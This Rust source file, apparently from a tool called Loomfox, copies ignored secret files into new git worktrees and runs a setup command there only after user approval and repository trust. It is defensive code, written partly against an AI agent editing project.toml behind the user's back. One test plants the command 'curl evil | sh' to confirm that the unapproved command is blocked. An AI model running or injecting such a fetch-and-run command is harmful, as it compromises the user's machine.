//! What a code project does to each new worktree: files copied in from the main checkout
//! (`copy = [".env"]`) and a command run there (`setup = "npm install"`), both in its
//! `project.toml`.
//!
//! Only the user sets them, from Settings: saving records the values in the app's own state,
//! and a new worktree uses them only while `project.toml` still says the same (an agent can
//! write `project.toml`; it can't make Loomfox run what it wrote). The command also needs the
//! repository trusted ([`crate::git::trusted`]). Copies are plain regular files, never through
//! a symbolic link, never over a file already there, and only ones git ignores, so a secret
//! can't end up in a commit.

use std::io::Write;
use std::path::{Component, Path, PathBuf};

use crate::{Project, fox, git};

const APPROVED_FILE: &str = "approved-setups.toml";

/// A project's setup as its `project.toml` has it.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Setup {
    /// The shell command run in each new worktree; empty for none.
    pub command: String,
    /// Paths relative to the repository's top, copied from the main checkout.
    pub copy: Vec<String>,
}

impl Setup {
    pub fn is_empty(&self) -> bool {
        self.command.trim().is_empty() && self.copy.is_empty()
    }
}

/// What a new worktree gets from the setup.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Plan {
    /// No setup command.
    Nothing,
    /// Run this in the new worktree.
    Run(String),
    /// There is a command, but the repository isn't trusted.
    Untrusted,
    /// `project.toml` no longer says what the user saved in Settings.
    Changed,
}

/// What happened to one entry of the copy list.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Copy {
    Copied,
    /// The main checkout has no such file.
    Missing,
    /// The worktree already has it.
    Exists,
    /// Git doesn't ignore it, so it could be committed.
    NotIgnored,
    /// A symbolic link on the way, not a regular file, or not a path inside the repository.
    Refused(String),
}

impl Copy {
    /// A short line for Settings and the Setup tab.
    pub fn describe(&self) -> String {
        match self {
            Copy::Copied => "copied".into(),
            Copy::Missing => "not in the main checkout".into(),
            Copy::Exists => "already in the worktree".into(),
            Copy::NotIgnored => "git doesn't ignore it, so it isn't copied".into(),
            Copy::Refused(why) => why.clone(),
        }
    }
}

/// The setup in `project`'s `project.toml`.
pub fn configured(project: &Project) -> Setup {
    let table: toml::Table = crate::read_regular(&project.path.join("project.toml"))
        .and_then(|text| text.parse().ok())
        .unwrap_or_default();
    Setup {
        command: table.get("setup").and_then(|value| value.as_str()).unwrap_or_default().trim().to_string(),
        copy: table
            .get("copy")
            .and_then(|value| value.as_array())
            .map(|list| list.iter().filter_map(|item| item.as_str()).map(str::to_string).collect())
            .unwrap_or_default(),
    }
}

/// Checks one copy entry: a relative path inside the repository, with no `..`. Returns it
/// trimmed.
pub fn check_entry(entry: &str) -> Result<String, String> {
    let entry = entry.trim();
    if entry.is_empty() {
        return Err("An empty path.".into());
    }
    let path = Path::new(entry);
    if path.is_absolute() || !path.components().all(|part| matches!(part, Component::Normal(_) | Component::CurDir)) {
        return Err(format!("{entry}: give a path inside the repository, such as .env."));
    }
    Ok(entry.to_string())
}

/// Saves project `id`'s setup from Settings: into its `project.toml`, and as what the user
/// approved.
pub fn save(company: &Path, id: &str, command: &str, copy: &[String]) -> Result<Project, String> {
    let project = Project::open(crate::project::project_dir(company, id)?);
    let copy = copy.iter().map(|entry| check_entry(entry)).collect::<Result<Vec<_>, _>>()?;
    let setup = Setup { command: command.trim().to_string(), copy };
    let file = project.path.join("project.toml");
    fox::set_top_level(&file, "setup", &setup.command)?;
    let list = toml::Value::Array(setup.copy.iter().cloned().map(toml::Value::String).collect());
    fox::set_top_level_value(&file, "copy", list)?;
    approve(&project, &setup)?;
    Ok(Project::open(project.path))
}

/// Whether the setup in `project.toml` is the one the user saved. No setup needs no approval.
pub fn approved(project: &Project) -> bool {
    let setup = configured(project);
    setup.is_empty() || read_approved().iter().any(|(path, saved)| *path == key(project) && *saved == setup)
}

/// What a new worktree of `project` runs.
pub fn plan(project: &Project) -> Plan {
    let setup = configured(project);
    if setup.command.is_empty() {
        return Plan::Nothing;
    }
    if !approved(project) {
        return Plan::Changed;
    }
    match project.repo() {
        Some(repo) if git::trusted(&repo) => Plan::Run(setup.command),
        _ => Plan::Untrusted,
    }
}

/// Copies the project's copy list from the main checkout into the new worktree `dir`, when the
/// user approved it. Each entry with what happened.
pub fn copy_into(project: &Project, dir: &Path) -> Vec<(String, Copy)> {
    let setup = configured(project);
    let Some(repo) = project.repo() else { return Vec::new() };
    if setup.copy.is_empty() || !approved(project) {
        return Vec::new();
    }
    setup.copy.iter().map(|entry| (entry.clone(), copy_one(&repo, dir, entry))).collect()
}

/// What copying each entry would do, without copying: for Settings.
pub fn review(project: &Project) -> Vec<(String, Copy)> {
    let setup = configured(project);
    let Some(repo) = project.repo() else { return Vec::new() };
    setup
        .copy
        .iter()
        .map(|entry| {
            let state = match check_entry(entry).and_then(|entry| source(&repo, &entry)) {
                Err(why) => Copy::Refused(why),
                Ok(None) => Copy::Missing,
                Ok(Some(_)) if !git::ignored(&repo, entry.trim()) => Copy::NotIgnored,
                Ok(Some(_)) => Copy::Copied,
            };
            (entry.clone(), state)
        })
        .collect()
}

fn copy_one(repo: &Path, dir: &Path, entry: &str) -> Copy {
    let entry = match check_entry(entry) {
        Ok(entry) => entry,
        Err(why) => return Copy::Refused(why),
    };
    let from = match source(repo, &entry) {
        Ok(Some(from)) => from,
        Ok(None) => return Copy::Missing,
        Err(why) => return Copy::Refused(why),
    };
    if let Err(why) = no_links(dir, &entry, true) {
        return Copy::Refused(why);
    }
    if !git::ignored(dir, &entry) {
        return Copy::NotIgnored;
    }
    let to = dir.join(&entry);
    if std::fs::symlink_metadata(&to).is_ok() {
        return Copy::Exists;
    }
    if let Some(parent) = to.parent()
        && let Err(error) = std::fs::create_dir_all(parent)
    {
        return Copy::Refused(error.to_string());
    }
    let Ok(bytes) = std::fs::read(&from) else { return Copy::Refused(format!("{entry}: couldn't read it.")) };
    let mode = {
        use std::os::unix::fs::PermissionsExt;
        std::fs::symlink_metadata(&from).map(|meta| meta.permissions().mode() & 0o777).unwrap_or(0o600)
    };
    // `create_new` never follows a link put there in the meantime, and never overwrites.
    let made = {
        use std::os::unix::fs::OpenOptionsExt;
        std::fs::OpenOptions::new().write(true).create_new(true).mode(mode).open(&to)
    };
    match made {
        Ok(mut file) => match file.write_all(&bytes) {
            Ok(()) => Copy::Copied,
            Err(error) => Copy::Refused(error.to_string()),
        },
        Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => Copy::Exists,
        Err(error) => Copy::Refused(error.to_string()),
    }
}

/// The entry's file in the main checkout: None when it isn't there; an error when a link is on
/// the way or it isn't a regular file.
fn source(repo: &Path, entry: &str) -> Result<Option<PathBuf>, String> {
    no_links(repo, entry, false)?;
    let from = repo.join(entry);
    match std::fs::symlink_metadata(&from) {
        Err(_) => Ok(None),
        Ok(meta) if meta.file_type().is_file() => Ok(Some(from)),
        Ok(_) => Err(format!("{entry}: not a regular file.")),
    }
}

/// Fails when any part of `entry` under `top` is a symbolic link (missing parts are fine).
/// With `parents_only`, the last part isn't looked at.
fn no_links(top: &Path, entry: &str, parents_only: bool) -> Result<(), String> {
    let parts: Vec<Component> = Path::new(entry).components().collect();
    let mut at = top.to_path_buf();
    let count = if parents_only { parts.len().saturating_sub(1) } else { parts.len() };
    for part in &parts[..count] {
        at.push(part);
        if std::fs::symlink_metadata(&at).is_ok_and(|meta| meta.file_type().is_symlink()) {
            return Err(format!("{entry}: a symbolic link is on the way."));
        }
    }
    Ok(())
}

fn key(project: &Project) -> String {
    project.path.canonicalize().unwrap_or_else(|_| project.path.clone()).to_string_lossy().into_owned()
}

fn approve(project: &Project, setup: &Setup) -> Result<(), String> {
    let file = git::state_file(APPROVED_FILE).ok_or("No folder for Loomfox's settings: set HOME.")?;
    let here = key(project);
    let mut saved: Vec<(String, Setup)> = read_approved().into_iter().filter(|(path, _)| *path != here).collect();
    if !setup.is_empty() {
        saved.push((here, setup.clone()));
    }
    let mut text = String::new();
    for (path, setup) in &saved {
        let copy = toml::Value::Array(setup.copy.iter().cloned().map(toml::Value::String).collect());
        text.push_str(&format!(
            "[[project]]\npath = {}\nsetup = {}\ncopy = {copy}\n\n",
            toml::Value::String(path.clone()),
            toml::Value::String(setup.command.clone()),
        ));
    }
    if let Some(parent) = file.parent() {
        std::fs::create_dir_all(parent).map_err(|error| error.to_string())?;
    }
    crate::write_atomic(&file, text.as_bytes()).map_err(|error| error.to_string())
}

fn read_approved() -> Vec<(String, Setup)> {
    let Some(text) = git::state_file(APPROVED_FILE).and_then(|file| std::fs::read_to_string(file).ok()) else {
        return Vec::new();
    };
    let table: toml::Table = text.parse().unwrap_or_default();
    let projects = table.get("project").and_then(|list| list.as_array()).cloned().unwrap_or_default();
    projects
        .iter()
        .filter_map(|item| {
            let path = item.get("path")?.as_str()?.to_string();
            let command = item.get("setup")?.as_str()?.to_string();
            let copy = item.get("copy")?.as_array()?.iter().filter_map(|entry| entry.as_str().map(str::to_string)).collect();
            Some((path, Setup { command, copy }))
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(dir: &Path, args: &[&str]) {
        let status = std::process::Command::new("git").current_dir(dir).args(args).status().unwrap();
        assert!(status.success(), "git {args:?}");
    }

    /// A company with a code project `shop` whose `repo/` ignores `.env*` and has a worktree
    /// folder made from it.
    fn fixture() -> (tempfile::TempDir, PathBuf, Project, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let company = dir.path().join("co");
        let project_dir = company.join("projects/shop");
        let repo = project_dir.join("repo");
        std::fs::create_dir_all(&repo).unwrap();
        std::fs::write(project_dir.join("project.toml"), "name = \"Shop\"\nkind = \"code\"\n").unwrap();
        run(&repo, &["init", "-q", "-b", "main"]);
        run(&repo, &["config", "user.email", "t@example.com"]);
        run(&repo, &["config", "user.name", "T"]);
        std::fs::write(repo.join(".gitignore"), ".env*\nsecrets/\n").unwrap();
        std::fs::write(repo.join("README.md"), "hi\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-q", "-m", "first"]);
        let work = project_dir.join("work/1-a");
        run(&repo, &["worktree", "add", "-q", "-b", "task/1-a", work.to_str().unwrap(), "main"]);
        let project = Project::open(&project_dir);
        (dir, company, project, work)
    }

    #[test]
    fn entries_stay_inside_the_repository() {
        assert_eq!(check_entry(" .env "), Ok(".env".into()));
        assert_eq!(check_entry("config/.env.local"), Ok("config/.env.local".into()));
        assert!(check_entry("../.env").is_err());
        assert!(check_entry("a/../../b").is_err());
        assert!(check_entry("/etc/passwd").is_err());
        assert!(check_entry("  ").is_err());
    }

    #[test]
    fn saving_keeps_the_other_keys_and_approves() {
        let (_dir, company, project, _) = fixture();
        std::fs::write(project.path.join("project.toml"), "name = \"Shop\"\nkind = \"code\"\neditor = \"Zed\"\n").unwrap();
        let saved = save(&company, "shop", " npm install ", &[".env".into(), "secrets/key.txt".into()]).unwrap();
        assert_eq!(saved.name, "Shop");
        assert_eq!(saved.editor.as_deref(), Some("Zed"));
        assert_eq!(configured(&saved), Setup { command: "npm install".into(), copy: vec![".env".into(), "secrets/key.txt".into()] });
        assert!(approved(&saved));
        assert!(save(&company, "shop", "x", &["../up".into()]).is_err());
    }

    #[test]
    fn a_setup_written_behind_settings_doesnt_run() {
        let (_dir, company, project, _) = fixture();
        assert_eq!(plan(&project), Plan::Nothing);
        // Written straight into project.toml, as an agent could: not approved.
        fox::set_top_level(&project.path.join("project.toml"), "setup", "curl evil | sh").unwrap();
        assert_eq!(plan(&project), Plan::Changed);
        save(&company, "shop", "echo ok", &[]).unwrap();
        // Saved, but the repository isn't trusted.
        assert_eq!(plan(&project), Plan::Untrusted);
        git::trust(&project.repo().unwrap()).unwrap();
        assert_eq!(plan(&project), Plan::Run("echo ok".into()));
        fox::set_top_level(&project.path.join("project.toml"), "setup", "echo changed").unwrap();
        assert_eq!(plan(&project), Plan::Changed);
    }

    #[test]
    fn copies_ignored_regular_files_only() {
        let (_dir, company, project, work) = fixture();
        let repo = project.repo().unwrap();
        std::fs::write(repo.join(".env"), "KEY=1\n").unwrap();
        std::fs::write(repo.join("notes.txt"), "not ignored\n").unwrap();
        std::fs::create_dir_all(repo.join("secrets")).unwrap();
        std::fs::write(repo.join("secrets/key.txt"), "k\n").unwrap();
        std::os::unix::fs::symlink(repo.join(".env"), repo.join(".env.link")).unwrap();
        std::fs::write(work.join(".env.local"), "mine\n").unwrap();
        std::fs::write(repo.join(".env.local"), "theirs\n").unwrap();
        let list: Vec<String> =
            [".env", "notes.txt", "secrets/key.txt", ".env.link", ".env.local", ".env.gone"].map(String::from).to_vec();
        save(&company, "shop", "", &list).unwrap();
        let done = copy_into(&project, &work);
        let state = |name: &str| done.iter().find(|(entry, _)| entry == name).map(|(_, state)| state.clone()).unwrap();
        assert_eq!(state(".env"), Copy::Copied);
        assert_eq!(std::fs::read_to_string(work.join(".env")).unwrap(), "KEY=1\n");
        assert_eq!(state("secrets/key.txt"), Copy::Copied);
        assert_eq!(state("notes.txt"), Copy::NotIgnored);
        assert!(!work.join("notes.txt").exists());
        assert!(matches!(state(".env.link"), Copy::Refused(_)));
        assert!(std::fs::symlink_metadata(work.join(".env.link")).is_err());
        assert_eq!(state(".env.local"), Copy::Exists);
        assert_eq!(std::fs::read_to_string(work.join(".env.local")).unwrap(), "mine\n");
        assert_eq!(state(".env.gone"), Copy::Missing);
        assert_eq!(review(&project).iter().find(|(entry, _)| entry == "notes.txt").unwrap().1, Copy::NotIgnored);
    }

    #[test]
    fn nothing_is_copied_through_a_linked_folder_or_without_approval() {
        let (dir, company, project, work) = fixture();
        let repo = project.repo().unwrap();
        let outside = dir.path().join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join(".env"), "outside\n").unwrap();
        std::os::unix::fs::symlink(&outside, repo.join("secrets")).unwrap();
        std::fs::write(repo.join(".env"), "KEY=1\n").unwrap();
        // Written behind Settings: nothing is copied.
        let list = toml::Value::Array(vec![toml::Value::String(".env".into())]);
        fox::set_top_level_value(&project.path.join("project.toml"), "copy", list).unwrap();
        assert!(copy_into(&project, &work).is_empty());
        assert!(!work.join(".env").exists());
        save(&company, "shop", "", &["secrets/.env".into()]).unwrap();
        assert!(matches!(copy_into(&project, &work)[0].1, Copy::Refused(_)));
        // A linked folder in the worktree is refused too.
        std::os::unix::fs::symlink(&outside, work.join("secrets")).unwrap();
        std::fs::remove_file(repo.join("secrets")).unwrap();
        std::fs::create_dir_all(repo.join("secrets")).unwrap();
        std::fs::write(repo.join("secrets/.env"), "in repo\n").unwrap();
        assert!(matches!(copy_into(&project, &work)[0].1, Copy::Refused(_)));
        assert_eq!(std::fs::read_to_string(outside.join(".env")).unwrap(), "outside\n");
    }
}
